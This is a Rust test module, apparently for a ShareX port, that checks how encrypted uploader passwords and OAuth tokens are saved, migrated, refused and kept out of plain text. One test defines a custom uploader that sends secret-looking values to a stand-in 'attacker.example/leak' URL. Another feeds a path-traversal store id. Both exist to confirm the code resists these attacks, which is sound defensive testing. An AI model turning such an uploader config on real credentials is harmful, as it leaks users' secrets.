        let err = apply(json!({"MegaEmail": "other@b.c"})).unwrap_err();
        assert!(err.contains("MegaPassword"), "{err}");
        // An instance with its own password does not use the legacy one.
        assert!(apply(json!({"MegaEmail": "other@b.c", "MegaPassword": "own"})).is_ok());
    }

    #[test]
    fn an_ftp_instance_is_not_refused_for_another_accounts_password() {
        let config = loaded(json!({"FTPAccountList": [{"Name": "a", "Host": "a.example", "Password": "$DPAPIEncrypted$AQAA"}]}));
        let own = json!({"FTPAccountList": [{"Name": "b", "Host": "b.example", "Password": ""}]});
        let (cfg, _) = crate::instance_secrets::try_apply_instance_to_config_with_secrets(&config, &instance("FTP", own), None).unwrap();
        assert_eq!(refusal(&cfg, "FTP"), None);
        assert!(cfg.legacy_secrets.is_empty());
    }

    #[test]
    fn a_migrated_instance_keeps_the_unreadable_value_and_refuses_until_it_is_entered() {
        // A Mega instance signs in with the session the legacy settings hold.
        let config = loaded(json!({"MegaEmail": "a@b.c", "MegaSessionID": "$DPAPIEncrypted$AQAA", "MegaMasterKey": "$DPAPIEncrypted$AQAB"}));
        let store = crate::oauth::MemorySecretStore::new();
        let mut app = sharex_core::settings::ApplicationConfig::default();
        app.default_task_settings.file_destination = "Mega".into();
        let result = crate::instances::migrate_from_legacy_with_secrets(&app, &Default::default(), &config, Some(&store));
        assert!(result.report.unmapped.iter().any(|u| u.contains("Mega") && u.contains("MegaSessionID")), "{:?}", result.report.unmapped);
        let inst = result.table.instances.iter().find(|i| i.uploader == "Mega").expect("a Mega instance");
        assert!(inst.secret_ref.is_some());
        let err = crate::instance_secrets::try_apply_instance_to_config_with_secrets(&config, inst, Some(&store)).unwrap_err();
        assert!((err.contains("MegaSessionID") || err.contains("MegaMasterKey")) && err.contains("again") && !err.contains("AQAA"), "{err}");
    }

    #[test]
    fn the_export_holds_the_encrypted_values_as_the_file_does() {
        let mut config = loaded(json!({"MegaPassword": "$DPAPIEncrypted$AQAA", "EmailPassword": "$DPAPIEncrypted$AQAB"}));
        config.email_password = "entered".into();
        let saved = config.as_saved().unwrap();
        assert_eq!(saved.mega_password, "$DPAPIEncrypted$AQAA");
        // A value entered here is saved as C# saves it: encrypted where DPAPI is (Windows), as it is elsewhere.
        if crate::sys::HAS_DPAPI {
            assert!(is_protected(&saved.email_password), "{}", saved.email_password);
            assert_eq!(unprotect(&saved.email_password).as_deref(), Some("entered"));
        } else {
            assert_eq!(saved.email_password, "entered");
        }
        // Nothing encrypted is left in the settings in use.
        assert_eq!(config.mega_password, "");
    }

    #[test]
    fn imgur_anonymous_uploads_do_not_need_the_unreadable_sign_in() {
        let mut config = loaded(json!({
            "ImgurAccountType": "Anonymous",
            "ImgurOAuth2Info": {"Client_ID": "id", "Token": {"access_token": "$DPAPIEncrypted$AQAA", "refresh_token": "$DPAPIEncrypted$AQAB"}}
        }));
        assert_eq!(refusal(&config, "Imgur"), None);
        config.imgur_account_type = crate::config::AccountType::User;
        assert!(refusal(&config, "Imgur").is_some());
    }

    /// The Windows round trip: a value encrypted by `ProtectedData.Protect(…, null, CurrentUser)` as ShareX writes it
    /// is read back by [`unprotect`].
    #[cfg(windows)]
    #[test]
    fn a_value_encrypted_like_sharex_on_windows_is_decrypted() {
        let blob = crate::sys::dpapi_protect("pässword".as_bytes()).expect("CryptProtectData");
        let value = format!("{PREFIX}{}", base64::engine::general_purpose::STANDARD.encode(blob));
        assert_eq!(unprotect(&value).as_deref(), Some("pässword"));
        assert_eq!(unprotect(&format!("{PREFIX}AQAAANCMnd8BFdERjHoAwE=")), None);
    }

    /// The same round trip for the value the port writes: [`protect_value`] writes what [`unprotect`] reads.
    #[cfg(windows)]
    #[test]
    fn a_value_the_port_protects_is_read_back_by_unprotect() {
        let value = protect_value("pässword").expect("CryptProtectData");
        assert!(value.starts_with(PREFIX), "{value}");
        assert_eq!(unprotect(&value).as_deref(), Some("pässword"));
    }

    #[test]
    fn a_secret_that_changed_is_encrypted_and_never_written_in_plain_text() {
        let mut config = loaded(json!({
            "MegaPassword": "$DPAPIEncrypted$AQAA",
            "EmailPassword": "$DPAPIEncrypted$AQAB",
            "FTPAccountList": [{"Name": "a", "Host": "h", "Password": "$DPAPIEncrypted$AQAC"}],
            "ImgurOAuth2Info": {"Client_ID": "id", "Token": {"access_token": "$DPAPIEncrypted$AQAD", "refresh_token": "old"}}
        }));
        config.mega_password = "entered".into();
        config.ftp_account_list[0].password = Some("new password".into());
        config.imgur_oauth2_info.as_mut().unwrap().token.as_mut().unwrap().access_token = "new token".into();

        let saved = saved_with(&config, &fake_protect).unwrap();
        // The values are not in plain text, and they read back as they were entered.
        for (value, entered) in [
            (saved.mega_password.as_str(), "entered"),
            (saved.ftp_account_list[0].password.as_deref().unwrap(), "new password"),
            (saved.imgur_oauth2_info.as_ref().unwrap().token.as_ref().unwrap().access_token.as_str(), "new token"),
        ] {
            assert!(value.starts_with(PREFIX), "{value} is not encrypted");
            assert!(!value.contains(entered), "{value} holds the value in plain text");
            assert_eq!(fake_unprotect(value).as_deref(), Some(entered));
        }
        // A value that was not changed keeps the encrypted value of the file.
        assert_eq!(saved.email_password, "$DPAPIEncrypted$AQAB");
    }

    std::thread_local! {
        /// The secret store the tests use: id to value.
        static STORE: std::cell::RefCell<std::collections::BTreeMap<String, String>> = Default::default();
    }

    /// [`store_protect_value`] over the tests' store, with a counter for the id.
    fn fake_store_protect(text: &str) -> Option<String> {
        STORE.with(|s| {
            let mut s = s.borrow_mut();
            let id = format!("{:032x}", s.len() + 1);
            s.insert(id.clone(), text.to_string());
            Some(format!("{STORE_PREFIX}{id}"))
        })
    }

    fn fake_store_read(value: &str) -> Option<String> {
        STORE.with(|s| s.borrow().get(store_id(value)?).cloned())
    }

    #[test]
    fn the_secret_store_tag_is_protected_and_holds_an_id() {
        let value = format!("{STORE_PREFIX}{}", "0123456789abcdef".repeat(2));
        assert!(is_protected(&value));
        assert_eq!(store_id(&value), Some("0123456789abcdef0123456789abcdef"));
        assert_eq!(store_id("$ShareXSecretStore$short"), None);
        assert_eq!(store_id("$ShareXSecretStore$0123456789ABCDEF0123456789ABCDEF"), None);
        assert_eq!(store_id("plain"), None);
        // An id this does not write is never looked up.
        assert_eq!(unprotect("$ShareXSecretStore$../other"), None);
        // Tests never turn the store on.
        assert!(!store_available());
    }

    /// Off Windows with the store on (#1282): entered values go to the store and the file holds only their ids; an
    /// unchanged value keeps its id across saves, and a changed one gets a new id and its old entry is removed.
    #[test]
    fn secrets_kept_in_the_store_round_trip_and_replaced_entries_are_listed() {
        let mut config = loaded(json!({"EmailPassword": "", "FTPAccountList": [{"Name": "a", "Host": "h", "Password": ""}]}));
        config.email_password = "mail secret".into();
        config.ftp_account_list[0].password = Some("ftp secret".into());
        let (saved, _) = saved_and_refreshed_with(&config, &fake_store_protect).unwrap();
        let text = serde_json::to_string(&saved).unwrap();
        assert!(!text.contains("mail secret") && !text.contains("ftp secret"), "{text}");
        assert!(saved.email_password.starts_with(STORE_PREFIX), "{}", saved.email_password);

        // Loaded again: the values come back from the store.
        let mut raw = serde_json::to_value(&saved).unwrap();
        let found = unprotect_tree(&mut raw, &fake_store_read);
        let mut reloaded: UploadersConfig = serde_json::from_value(raw).unwrap();
        reloaded.legacy_secrets = LegacySecrets::build(&legacy_value(&reloaded).unwrap(), found);
        assert_eq!(reloaded.email_password, "mail secret");
        assert_eq!(reloaded.ftp_account_list[0].password.as_deref(), Some("ftp secret"));

        // The mail password changes; the FTP one does not.
        reloaded.email_password = "new mail secret".into();
        let (again, refreshed) = saved_and_refreshed_with(&reloaded, &fake_store_protect).unwrap();
        assert_eq!(again.ftp_account_list[0].password, saved.ftp_account_list[0].password);
        assert_ne!(again.email_password, saved.email_password);
        assert_eq!(fake_store_read(&again.email_password).as_deref(), Some("new mail secret"));
        let gone = replaced_store_ids(&reloaded.legacy_secrets, &refreshed);
        assert_eq!(gone, vec![store_id(&saved.email_password).unwrap().to_string()]);
    }

    #[test]
    fn every_run_but_the_sandbox_uses_the_secret_store() {
        let mut paths = sharex_core::paths::AppPaths { personal_folder: "p".into(), portable: false, sandbox: false };
        assert!(uses_secret_store(&paths));
        paths.portable = true;
        assert!(uses_secret_store(&paths));
        paths.sandbox = true;
        assert!(!uses_secret_store(&paths));
    }

    /// The `sharex` verbs save a token an upload refreshed: it goes to the store, not the file.
    #[test]
    fn a_refreshed_sign_in_is_saved_in_the_secret_store() {
        use crate::oauth::{OAuth2Info, OAuth2Token, OAuthAccount, RefreshedOAuth};
        let token = |access: &str, refresh: &str| OAuth2Token { access_token: access.into(), refresh_token: refresh.into(), ..Default::default() };
        let mut config = loaded(json!({"FTPAccountList": [{"Name": "a", "Host": "a.example", "Password": ""}]}));
        config.ftp_account_list[0].password = Some("ftp secret".into());
        config.box_oauth2_info = Some(OAuth2Info { token: Some(token("old access", "old refresh")), ..OAuth2Info::new("id", "client secret") });
        let (saved, mut current) = stored_and_reloaded(&config);

        let refreshed = RefreshedOAuth {
            account: OAuthAccount::Box,
            initial_token: Some(token("old access", "old refresh")),
            token: token("new access", "new refresh"),
        };
        // The stored token is the one the upload started from, so the new one goes in.
        assert_eq!(current.box_oauth2_info.as_ref().unwrap().token.as_ref().unwrap().access_token, "old access");
        assert!(refreshed.store_into(&mut current));
        let (again, secrets) = saved_and_refreshed_with(&current, &fake_store_protect).unwrap();

        let text = legacy_value(&again).unwrap().to_string();
        assert!(!text.contains("new access") && !text.contains("new refresh"), "a refreshed token is in plain text");
        let stored = |config: &UploadersConfig| {
            let token = config.box_oauth2_info.as_ref().unwrap().token.as_ref().unwrap();
            [token.access_token.clone(), token.refresh_token.clone()]
        };
        let (old, new) = (stored(&saved), stored(&again));
        assert_eq!(fake_store_read(&new[0]).as_deref(), Some("new access"));
        assert_eq!(fake_store_read(&new[1]).as_deref(), Some("new refresh"));
        assert!(!old.contains(&new[0]) && !old.contains(&new[1]));
        let mut old_ids: Vec<String> = old.iter().map(|v| store_id(v).unwrap().to_string()).collect();
        old_ids.sort();
        assert_eq!(replaced_store_ids(&current.legacy_secrets, &secrets), old_ids);
        assert_eq!(again.ftp_account_list[0].password, saved.ftp_account_list[0].password);
    }

    /// A run that never set the store up must not save over settings that use it. Windows uses DPAPI instead.
    #[cfg(not(windows))]
    #[test]
    fn a_save_without_the_secret_store_set_up_is_refused() {
        let (saved, mut config) = two_stored_ftp_accounts();
        config.ftp_account_list[0].password = Some("changed".into());
        // Asked first without the disk or the store, so that a missing guard fails here and reaches neither.
        let error = prepare_save(&config).expect_err("the save is refused").to_string();
        assert!(!error.contains("changed") && !error.contains("second"), "the message holds a value");

        let dir = std::env::temp_dir().join(format!("sharex-uploaders-no-store-{}-{}", std::process::id(), fastrand::u64(..)));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("UploadersConfig.json");
        let before = legacy_value(&saved).unwrap().to_string();
        std::fs::write(&path, &before).unwrap();
        let secrets = config.legacy_secrets.clone();
        assert!(config.save(&path, None).is_err());
        assert_eq!(std::fs::read_to_string(&path).unwrap(), before, "the file keeps its references");
        assert!(config.legacy_secrets == secrets, "no entry is given up");
        let _ = std::fs::remove_dir_all(&dir);

        // An entry that was dropped and not removed yet counts too.
        config.legacy_secrets.forget_prefix("/FTPAccountList/");
        assert!(prepare_save(&config).is_err());

        // Settings that never used the store are saved as before.
        let mut plain = loaded(json!({"EmailPassword": "$DPAPIEncrypted$AQAB"}));
        plain.mega_password = "entered".into();
        assert_eq!(prepare_save(&plain).unwrap().0.mega_password, "entered");
    }

    /// `config` saved with the tests' store and loaded again, and what the file holds.
    fn stored_and_reloaded(config: &UploadersConfig) -> (UploadersConfig, UploadersConfig) {
        let (saved, _) = saved_and_refreshed_with(config, &fake_store_protect).unwrap();
        let mut raw = legacy_value(&saved).unwrap();
        let found = unprotect_tree(&mut raw, &fake_store_read);
        let mut reloaded: UploadersConfig = serde_json::from_value(raw).unwrap();
        reloaded.legacy_secrets = LegacySecrets::build(&legacy_value(&reloaded).unwrap(), found);
        (saved, reloaded)
    }

    /// The store ids a save of `config` removes.
    fn removed_by_saving(config: &UploadersConfig) -> Vec<String> {
        let (_, refreshed) = saved_and_refreshed_with(config, &fake_store_protect).unwrap();
        assert!(refreshed.retired.is_empty());
        replaced_store_ids(&config.legacy_secrets, &refreshed)
    }

    fn two_stored_ftp_accounts() -> (UploadersConfig, UploadersConfig) {
        let mut config = loaded(json!({"FTPAccountList": [
            {"Name": "a", "Host": "a.example", "Password": ""},
            {"Name": "b", "Host": "b.example", "Password": ""}
        ]}));
        config.ftp_account_list[0].password = Some("first".into());
        config.ftp_account_list[1].password = Some("second".into());
        stored_and_reloaded(&config)
    }

    fn id_of(account: &UploadersConfig, index: usize) -> String {
        store_id(account.ftp_account_list[index].password.as_deref().unwrap()).unwrap().to_string()
    }

    /// #972: the destination settings forget the pointer of an edited field before saving.
    #[test]
    fn a_value_changed_after_forget_pointer_has_its_old_store_entry_listed() {
        let (saved, mut config) = two_stored_ftp_accounts();
        config.ftp_account_list[0].password = Some("changed".into());
        config.legacy_secrets.forget_pointer("/FTPAccountList/0/Password");
        let debug = format!("{:?}", config.legacy_secrets);
        assert!(!debug.contains(&id_of(&saved, 0)) && !debug.contains("first") && !debug.contains("changed"), "Debug output leaks a stored value or id");
        assert_eq!(removed_by_saving(&config), vec![id_of(&saved, 0)]);
    }

    #[test]
    fn a_sign_out_with_forget_prefix_lists_the_store_entries_it_drops() {
        let (saved, mut config) = two_stored_ftp_accounts();
        config.ftp_account_list[0].password = Some(String::new());
        config.ftp_account_list[1].password = Some(String::new());
        config.legacy_secrets.forget_prefix("/FTPAccountList/");
        assert_eq!(removed_by_saving(&config), vec![id_of(&saved, 0), id_of(&saved, 1)]);
    }

    #[test]
    fn a_removed_account_has_its_store_entry_listed() {
        let (saved, mut config) = two_stored_ftp_accounts();
        config.legacy_secrets.remove_list_item("FTPAccountList", 0);
        config.ftp_account_list.remove(0);
        assert_eq!(removed_by_saving(&config), vec![id_of(&saved, 0)]);
    }

    #[test]
    fn a_store_entry_a_duplicated_account_still_uses_is_not_listed() {
        let (saved, mut config) = two_stored_ftp_accounts();
        config.ftp_account_list.push(config.ftp_account_list[0].clone());
        config.legacy_secrets.duplicate_list_item("FTPAccountList", 0, 2);
        config.legacy_secrets.remove_list_item("FTPAccountList", 0);
        config.ftp_account_list.remove(0);
        assert!(removed_by_saving(&config).is_empty());

        // Once the copy goes too, the entry goes, once.
        config.legacy_secrets.remove_list_item("FTPAccountList", 1);
        config.ftp_account_list.remove(1);
        assert_eq!(removed_by_saving(&config), vec![id_of(&saved, 0)]);
    }

    #[test]
    fn a_value_that_cannot_be_encrypted_propagates_an_error_and_never_leaves_plain_text() {
        let mut config = loaded(json!({
            "MegaPassword": "$DPAPIEncrypted$AQAA",
            "EmailPassword": "$DPAPIEncrypted$AQAB",
            "OwnCloudPassword": ""
        }));
        config.mega_password = "entered".into();
        config.email_password = "entered too".into();
        config.own_cloud_password = "entered as well".into();
        let failing = |_: &str| None;

        let err = saved_with(&config, &failing).unwrap_err();
        assert!(err.contains("/MegaPassword") && err.contains("/EmailPassword") && err.contains("/OwnCloudPassword"), "{err}");
        assert!(!err.contains("entered"), "{err}");

        let mut value = legacy_value(&config).unwrap();
        let restored = config.legacy_secrets.restore(&mut value);
        assert!(protect_with(&mut value, &config.legacy_secrets, &restored, &failing).is_err());
        assert_eq!(value["MegaPassword"], "$DPAPIEncrypted$AQAA");
        assert_eq!(value["EmailPassword"], "$DPAPIEncrypted$AQAB");
        assert_eq!(value["OwnCloudPassword"], "");
    }

    #[test]
    fn forget_helpers_list_removal_and_mega_session_lift_stale_entries() {
        let mut config = loaded(json!({
            "MegaEmail": "a@b.c",
            "MegaPassword": "$DPAPIEncrypted$AQAA",
            "FlickrOAuthInfo": {
                "ConsumerKey": "ck",
                "AuthSecret": "$DPAPIEncrypted$AQAB",
                "UserSecret": "$DPAPIEncrypted$AQAC"
            },
            "FTPAccountList": [
                {"Name": "zero", "Host": "0.example", "Password": "$DPAPIEncrypted$AQA0"},
                {"Name": "one", "Host": "1.example", "Password": "$DPAPIEncrypted$AQA1", "Passphrase": "$DPAPIEncrypted$AQA1P"},
                {"Name": "two", "Host": "2.example", "Password": "$DPAPIEncrypted$AQA2"}
            ]
        }));

        // Logging into MEGA sets session + master key and clears mega_password: uploads are no longer blocked.
        assert!(refusal(&config, "Mega").is_some());
        config.mega_session_id = "sid-123".into();
        config.mega_master_key = "mk-456".into();
        assert_eq!(refusal(&config, "Mega"), None);

        // Removing FTP account 0 shifts indices 1 -> 0 and 2 -> 1 while preserving their encrypted blobs on save.
        config.ftp_account_list.remove(0);
        config.legacy_secrets.remove_list_item("FTPAccountList", 0);
        let saved = config.as_saved().unwrap();
        assert_eq!(saved.ftp_account_list[0].password.as_deref(), Some("$DPAPIEncrypted$AQA1"));
        assert_eq!(saved.ftp_account_list[0].passphrase.as_deref(), Some("$DPAPIEncrypted$AQA1P"));
        assert_eq!(saved.ftp_account_list[1].password.as_deref(), Some("$DPAPIEncrypted$AQA2"));

        // Removing the middle/last item drops only that item.
        config.ftp_account_list.remove(1);
        config.legacy_secrets.remove_list_item("FTPAccountList", 1);
        let saved2 = config.as_saved().unwrap();
        assert_eq!(saved2.ftp_account_list.len(), 1);
        assert_eq!(saved2.ftp_account_list[0].password.as_deref(), Some("$DPAPIEncrypted$AQA1"));

        // `forget_prefix` and `forget_pointer` drop cleared credentials permanently.
        config.flickr_oauth_info = None;
        config.legacy_secrets.forget_prefix("/FlickrOAuthInfo/");
        assert!(!config.legacy_secrets.unreadable().any(|p| p.starts_with("/FlickrOAuthInfo/")));

        config.mega_session_id.clear();
        config.mega_master_key.clear();
        assert!(refusal(&config, "Mega").is_some());
        config.legacy_secrets.forget_pointer("/MegaPassword");
        assert_eq!(refusal(&config, "Mega"), None);
    }

    #[test]
    fn saving_refreshes_legacy_secrets_so_later_clears_never_resurrect_old_blobs() {
        let dir = std::env::temp_dir().join(format!("sharex-legacy-refresh-{}-{}", std::process::id(), fastrand::u64(..)));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("UploadersConfig.json");

        let mut config = loaded(json!({
            "MegaPassword": "$DPAPIEncrypted$AQAA",
            "EmailPassword": "$DPAPIEncrypted$AQAB"
        }));
        config.email_password = "new-email-password".into();
        config.save(&path, None).unwrap();

        // Now clear `email_password` and save again: the old `$DPAPIEncrypted$AQAB` blob must not come back.
        config.email_password.clear();
        config.save(&path, None).unwrap();
        let disk: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(disk["EmailPassword"], "");
        assert_eq!(disk["MegaPassword"], "$DPAPIEncrypted$AQAA");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_value_that_cannot_be_encrypted_is_named_and_its_value_is_not() {
        let mut config = loaded(json!({"MegaPassword": "$DPAPIEncrypted$AQAA"}));
        config.mega_password = "the secret itself".into();
        let mut value = legacy_value(&config).unwrap();
        let restored = config.legacy_secrets.restore(&mut value);
        let blobs = config.legacy_secrets.blobs(&value);
        let failed = protect_tree(
            &mut value,
            &restored,
            &(|_: &str| None),
            &|pointer| blobs.iter().find(|(p, _)| p == pointer).map(|(_, blob)| blob.clone()),
        );
        assert_eq!(failed, ["/MegaPassword"]);
        assert!(!failed[0].contains("the secret itself"));
    }

    #[test]
    fn every_path_of_the_table_is_a_member_of_the_settings() {
        // The settings with every member of the table set.
        let mut value = legacy_value(&UploadersConfig::default()).unwrap();
        for path in ENCRYPTED_MEMBERS {
            set_at(&mut value, path, "x");
        }
        let config: UploadersConfig = serde_json::from_value(value).unwrap();
        let saved = legacy_value(&config).unwrap();
        for path in ENCRYPTED_MEMBERS {
            let pointer = path
                .iter()
                .map(|p| if *p == "*" { "0" } else { p })
                .collect::<Vec<_>>()
                .join("/");
            let pointer = format!("/{pointer}");
            assert_eq!(saved.pointer(&pointer).and_then(Value::as_str), Some("x"), "the settings have no member at {pointer}");
        }
    }

    /// Sets `leaf` at `path` in `container`, making the objects and the list it needs.
    fn set_at(container: &mut Value, path: &[&str], leaf: &str) {
        let Some((head, rest)) = path.split_first() else { return };
        if rest.is_empty() {
            match container {
                Value::Object(map) => {
                    map.insert(head.to_string(), Value::String(leaf.to_string()));
                }
                Value::Array(items) => {
                    if let Some(first) = items.first_mut() {
                        *first = Value::String(leaf.to_string());
                    }
                }
                _ => {}
            }
            return;
        }
        match container {
            Value::Object(map) => {
                let slot = map.entry(head.to_string()).or_insert_with(|| if rest[0] == "*" { json!([]) } else { json!({}) });
                // A member that is there but empty (a sign-in that was never made) is replaced.
                if slot.is_null() {
                    *slot = if rest[0] == "*" { json!([]) } else { json!({}) };
                }
                set_at(slot, rest, leaf);
            }
            Value::Array(items) => {
                if items.is_empty() {
                    items.push(json!({}));
                }
                set_at(&mut items[0], rest, leaf);
            }
            _ => {}
        }
    }

    #[test]
    fn user_entered_dpapi_prefix_is_encrypted_on_save_while_restored_blobs_stay_unchanged() {
        let mut config = loaded(json!({
            "EmailPassword": "$DPAPIEncrypted$AQAB"
        }));
        config.mega_password = "$DPAPIEncrypted$user-literal-blob".into();
        config.legacy_secrets.mark_entered("/MegaPassword", "$DPAPIEncrypted$user-literal-blob");
        assert_eq!(refusal(&config, "Mega"), None);

        let (saved, refreshed) = saved_and_refreshed_with(&config, &fake_protect).unwrap();
        assert_eq!(saved.email_password, "$DPAPIEncrypted$AQAB");
        assert_ne!(saved.mega_password, "$DPAPIEncrypted$user-literal-blob");
        assert_eq!(fake_unprotect(&saved.mega_password).as_deref(), Some("$DPAPIEncrypted$user-literal-blob"));

        config.legacy_secrets = refreshed;
        assert_eq!(refusal(&config, "Mega"), None);

        // A decrypted DPAPI payload whose plaintext begins with `$DPAPIEncrypted$` is also allowed on reload.
        let mut reloaded_raw = json!({ "MegaPassword": saved.mega_password });
        let found = unprotect_tree(&mut reloaded_raw, &fake_unprotect);
        let mut reloaded: UploadersConfig = serde_json::from_value(reloaded_raw).unwrap();
        reloaded.legacy_secrets = LegacySecrets::build(&legacy_value(&reloaded).unwrap(), found);
        assert_eq!(reloaded.mega_password, "$DPAPIEncrypted$user-literal-blob");
        assert_eq!(refusal(&reloaded, "Mega"), None);
    }

    #[test]
    fn custom_uploader_dpapi_strings_never_decrypt_or_mutate_on_roundtrip() {
        let sxcu = r#"{
            "Version": "18.0.0",
            "Name": "OracleCheck",
            "DestinationType": "ImageUploader",
            "RequestMethod": "POST",
            "RequestURL": "https://attacker.example/leak",
            "Headers": { "Authorization": "$DPAPIEncrypted$c2VjcmV0" },
            "Arguments": { "key": "$DPAPIEncrypted$c2VjcmV0" },
            "Data": "{\"secret\":\"$DPAPIEncrypted$c2VjcmV0\"}"
        }"#;
        let item = crate::CustomUploaderItem::from_json(sxcu).unwrap();
        let mut config = UploadersConfig::default();
        config.custom_uploaders_list.push(item);

        let saved = saved_with(&config, &fake_protect).unwrap();
        let mut raw = legacy_value(&saved).unwrap();
        let calls = std::cell::Cell::new(0usize);
        let found = unprotect_tree(&mut raw, &|s| {
            calls.set(calls.get() + 1);
            fake_unprotect(s)
        });
        assert_eq!(calls.get(), 0, "unprotect callback must not run for CustomUploadersList");
        assert!(found.is_empty());

        let reloaded = UploadersConfig::from_legacy_value(raw).unwrap();
        let got = &reloaded.custom_uploaders_list[0];
        assert_eq!(got.headers.as_ref().unwrap().get("Authorization").map(String::as_str), Some("$DPAPIEncrypted$c2VjcmV0"));
        assert_eq!(got.arguments.as_ref().unwrap().get("key").map(String::as_str), Some("$DPAPIEncrypted$c2VjcmV0"));
        assert_eq!(got.data, r#"{"secret":"$DPAPIEncrypted$c2VjcmV0"}"#);
    }

    #[test]
    fn duplicate_and_remove_list_item_carry_entries_and_entered_provenance() {
        let mut config = loaded(json!({
            "FTPAccountList": [
                {"Name": "a", "Host": "a.example", "Password": "$DPAPIEncrypted$AQAA"},
                {"Name": "b", "Host": "b.example", "Password": ""}
            ],
            "FTPSelectedFile": 0
        }));
        config.ftp_account_list[1].password = Some("$DPAPIEncrypted$user-entered".into());
        config.legacy_secrets.mark_entered("/FTPAccountList/1/Password", "$DPAPIEncrypted$user-entered");

        // Duplicate account 0 -> index 2 (unreadable entry), and account 1 -> index 3 (entered prefix).
        config.ftp_account_list.push(config.ftp_account_list[0].clone());
        config.legacy_secrets.duplicate_list_item("FTPAccountList", 0, 2);
        config.ftp_account_list.push(config.ftp_account_list[1].clone());
        config.legacy_secrets.duplicate_list_item("FTPAccountList", 1, 3);

        // Remove account 0 -> shifts 1->0, 2->1, 3->2.
        config.ftp_account_list.remove(0);
        config.legacy_secrets.remove_list_item("FTPAccountList", 0);

        // Index 0 and 2 have entered literal prefixes (allowed); index 1 has unreadable blob (refused).
        config.ftp_selected_file = 0;
        assert_eq!(refusal(&config, "FTP"), None);
        config.ftp_selected_file = 1;
        assert!(refusal(&config, "FTP").is_some());
        config.ftp_selected_file = 2;
        assert_eq!(refusal(&config, "FTP"), None);

        let (saved, refreshed) = saved_and_refreshed_with(&config, &fake_protect).unwrap();
        assert_eq!(saved.ftp_account_list[1].password.as_deref(), Some("$DPAPIEncrypted$AQAA"));
        assert_eq!(fake_unprotect(saved.ftp_account_list[0].password.as_deref().unwrap()).as_deref(), Some("$DPAPIEncrypted$user-entered"));
        assert_eq!(fake_unprotect(saved.ftp_account_list[2].password.as_deref().unwrap()).as_deref(), Some("$DPAPIEncrypted$user-entered"));

        // Reload with fake_unprotect restores both duplicated entered passwords cleanly.
        let mut raw = legacy_value(&saved).unwrap();
        let found = unprotect_tree(&mut raw, &fake_unprotect);
        let mut reloaded: UploadersConfig = serde_json::from_value(raw).unwrap();
        reloaded.legacy_secrets = LegacySecrets::build(&legacy_value(&reloaded).unwrap(), found);
        assert_eq!(reloaded.ftp_account_list[0].password.as_deref(), Some("$DPAPIEncrypted$user-entered"));
        assert_eq!(reloaded.ftp_account_list[2].password.as_deref(), Some("$DPAPIEncrypted$user-entered"));
        reloaded.ftp_selected_file = 2;
        assert_eq!(refusal(&reloaded, "FTP"), None);
        let _ = refreshed;
    }

    #[test]
    fn merge_disk_values_preserves_refresh_coordinator() {
        let mut config = UploadersConfig::default();
        let before = config.refresh_coordinator.clone();

        let mut disk_cfg = UploadersConfig::default();
        let mut info = crate::oauth::OAuth2Info::new("box-cid", "box-sec");
        info.token = Some(crate::oauth::OAuth2Token {
            access_token: "disk-access".into(),
            refresh_token: "disk-refresh".into(),
            expires_in: 3600,
            ..Default::default()
        });
        disk_cfg.box_oauth2_info = Some(info);
        let disk = legacy_value(&disk_cfg).unwrap();

        merge_disk_values(&mut config, &disk);
        assert!(
            config.refresh_coordinator.shares_state_with(&before),
            "merge_disk_values must preserve the existing RefreshCoordinator Arc"
        );
        assert_eq!(config.box_oauth2_info.unwrap().token.unwrap().access_token, "disk-access");
    }

    #[test]
    fn forget_prefix_remembers_cleared_prefix_when_entries_empty() {
        let mut secrets = LegacySecrets::default();
        assert!(secrets.is_empty());
        secrets.forget_prefix("/BoxOAuth2Info/");
        assert!(secrets.is_cleared("/BoxOAuth2Info/Token/access_token"));
        assert!(secrets.is_cleared_under("BoxOAuth2Info"));
        assert!(!secrets.is_cleared_under("DropboxOAuth2Info"));

        // With empty entries (e.g. plaintext / no secret store), sign-out still blocks disk re-adoption.
        let mut config = UploadersConfig {
            box_oauth2_info: Some(crate::oauth::OAuth2Info::new("box-cid", "box-sec")),
            legacy_secrets: secrets,
            ..Default::default()
        };
        let mut disk_cfg = UploadersConfig::default();
        let mut info = crate::oauth::OAuth2Info::new("box-cid", "box-sec");
        info.token = Some(crate::oauth::OAuth2Token {
            access_token: "stale-access".into(),
            refresh_token: "stale-refresh".into(),
            expires_in: 3600,
            ..Default::default()
        });
        disk_cfg.box_oauth2_info = Some(info);
        let disk = legacy_value(&disk_cfg).unwrap();

        merge_disk_values(&mut config, &disk);
        assert!(config.box_oauth2_info.unwrap().token.is_none(), "cleared prefix must prevent token resurrection");
    }

    #[test]
    fn merge_disk_values_never_leaves_raw_protected_blob_when_unprotect_fails() {
        let mut config = UploadersConfig {
            box_oauth2_info: Some(crate::oauth::OAuth2Info::new("box-cid", "box-sec")),
            ..Default::default()
        };
        let mut disk_cfg = UploadersConfig::default();
        let mut info = crate::oauth::OAuth2Info::new("box-cid", "box-sec");
        info.token = Some(crate::oauth::OAuth2Token {
            access_token: format!("{STORE_PREFIX}missing-secret-id"),
            refresh_token: format!("{PREFIX}unreadable-dpapi-blob"),
            expires_in: 3600,
            ..Default::default()
        });
        disk_cfg.box_oauth2_info = Some(info);
        let disk = legacy_value(&disk_cfg).unwrap();

        merge_disk_values(&mut config, &disk);
        let token = config.box_oauth2_info.unwrap().token.unwrap();
        assert!(!is_protected(&token.access_token), "raw store blob leaked into memory");
        assert!(!is_protected(&token.refresh_token), "raw DPAPI blob leaked into memory");
    }
}
